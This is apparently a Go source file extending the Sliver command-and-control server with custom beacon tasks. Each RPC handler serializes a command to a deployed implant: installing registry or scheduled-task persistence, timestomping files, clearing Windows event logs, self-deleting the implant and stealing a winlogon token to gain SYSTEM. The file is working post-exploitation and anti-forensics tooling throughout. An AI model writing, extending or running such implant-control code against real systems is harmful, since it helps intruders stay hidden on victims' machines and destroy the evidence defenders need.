package rpc

import (
	"context"
	"encoding/binary"
	"strings"

	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
	"github.com/bishopfox/sliver/server/db"
)

// vmBeaconTask queues a raw-binary task to a beacon and sets up the async response.
// msgType is one of MsgVM* (10001-10006). data is the binary payload our Rust handlers expect.
func (rpc *Server) vmBeaconTask(ctx context.Context, beaconID string, msgType uint32, taskDesc string, data []byte) (*sliverpb.VMResult, error) {
	resp := &sliverpb.VMResult{Response: &commonpb.Response{}}
	beacon, err := db.BeaconByID(beaconID)
	if beacon == nil || err != nil {
		return nil, ErrInvalidBeaconID
	}
	taskResp := resp.GetResponse()
	taskResp.Async = true
	taskResp.BeaconID = beacon.ID.String()
	task, err := beacon.Task(&sliverpb.Envelope{
		Type: msgType,
		Data: data,
	})
	if err != nil {
		return nil, ErrDatabaseFailure
	}
	task.Description = taskDesc
	if err := db.Session().Save(task).Error; err != nil {
		return nil, ErrDatabaseFailure
	}
	taskResp.TaskID = task.ID.String()
	return resp, nil
}

// VMPersistInstall - Install persistence via registry run key or scheduled task.
// Binary encoding: [1-byte method][UTF-8 path]
func (rpc *Server) VMPersistInstall(ctx context.Context, req *sliverpb.VMPersistInstallReq) (*sliverpb.VMResult, error) {
	if req.Request == nil {
		return nil, ErrMissingRequestField
	}
	data := []byte{byte(req.Method)}
	data = append(data, []byte(req.Path)...)
	return rpc.vmBeaconTask(ctx, req.Request.BeaconID, sliverpb.MsgVMPersistInstallReq, "VMPersistInstall", data)
}

// VMPersistRemove - Remove persistence entry.
// Binary encoding: [1-byte method]
func (rpc *Server) VMPersistRemove(ctx context.Context, req *sliverpb.VMPersistRemoveReq) (*sliverpb.VMResult, error) {
	if req.Request == nil {
		return nil, ErrMissingRequestField
	}
	data := []byte{byte(req.Method)}
	return rpc.vmBeaconTask(ctx, req.Request.BeaconID, sliverpb.MsgVMPersistRemoveReq, "VMPersistRemove", data)
}

// VMPersistCheck - Check if persistence is installed.
// Binary encoding: [1-byte method]
func (rpc *Server) VMPersistCheck(ctx context.Context, req *sliverpb.VMPersistCheckReq) (*sliverpb.VMResult, error) {
	if req.Request == nil {
		return nil, ErrMissingRequestField
	}
	data := []byte{byte(req.Method)}
	return rpc.vmBeaconTask(ctx, req.Request.BeaconID, sliverpb.MsgVMPersistCheckReq, "VMPersistCheck", data)
}

// VMTimestomp - Modify file timestamps via NtSetInformationFile.
// Binary encoding: [4-byte LE path_len][UTF-8 path][8-byte i64 creation][8-byte i64 lastaccess][8-byte i64 lastwrite][8-byte i64 changetime]
func (rpc *Server) VMTimestomp(ctx context.Context, req *sliverpb.VMTimestompReq) (*sliverpb.VMResult, error) {
	if req.Request == nil {
		return nil, ErrMissingRequestField
	}
	pathBytes := []byte(req.Path)
	data := make([]byte, 4+len(pathBytes)+32)
	binary.LittleEndian.PutUint32(data[0:4], uint32(len(pathBytes)))
	copy(data[4:], pathBytes)
	off := 4 + len(pathBytes)
	binary.LittleEndian.PutUint64(data[off:off+8], uint64(req.CreationTime))
	binary.LittleEndian.PutUint64(data[off+8:off+16], uint64(req.LastAccessTime))
	binary.LittleEndian.PutUint64(data[off+16:off+24], uint64(req.LastWriteTime))
	binary.LittleEndian.PutUint64(data[off+24:off+32], uint64(req.ChangeTime))
	return rpc.vmBeaconTask(ctx, req.Request.BeaconID, sliverpb.MsgVMTimestompReq, "VMTimestomp", data)
}

// VMEventLogClear - Clear a Windows event log channel.
// Binary encoding: [UTF-8 channel name, null-terminated]
func (rpc *Server) VMEventLogClear(ctx context.Context, req *sliverpb.VMEventLogClearReq) (*sliverpb.VMResult, error) {
	if req.Request == nil {
		return nil, ErrMissingRequestField
	}
	ch := strings.TrimRight(req.Channel, "\x00") + "\x00"
	return rpc.vmBeaconTask(ctx, req.Request.BeaconID, sliverpb.MsgVMEventLogClearReq, "VMEventLogClear", []byte(ch))
}

// VMSelfDestruct - Remove persistence and delete the implant binary.
func (rpc *Server) VMSelfDestruct(ctx context.Context, req *sliverpb.VMSelfDestructReq) (*sliverpb.VMResult, error) {
	if req.Request == nil {
		return nil, ErrMissingRequestField
	}
	return rpc.vmBeaconTask(ctx, req.Request.BeaconID, sliverpb.MsgVMSelfDestructReq, "VMSelfDestruct", []byte{})
}

// VMGetSystem - Elevate to SYSTEM via winlogon token theft (beacon-compatible getsystem).
// Sends InvokeGetSystemReq with empty data; our Rust handle_get_system ignores the payload.
func (rpc *Server) VMGetSystem(ctx context.Context, req *sliverpb.InvokeGetSystemReq) (*sliverpb.GetSystem, error) {
	resp := &sliverpb.GetSystem{Response: &commonpb.Response{}}
	err := rpc.asyncGenericHandler(req, resp)
	return resp, rpcError(err)
}
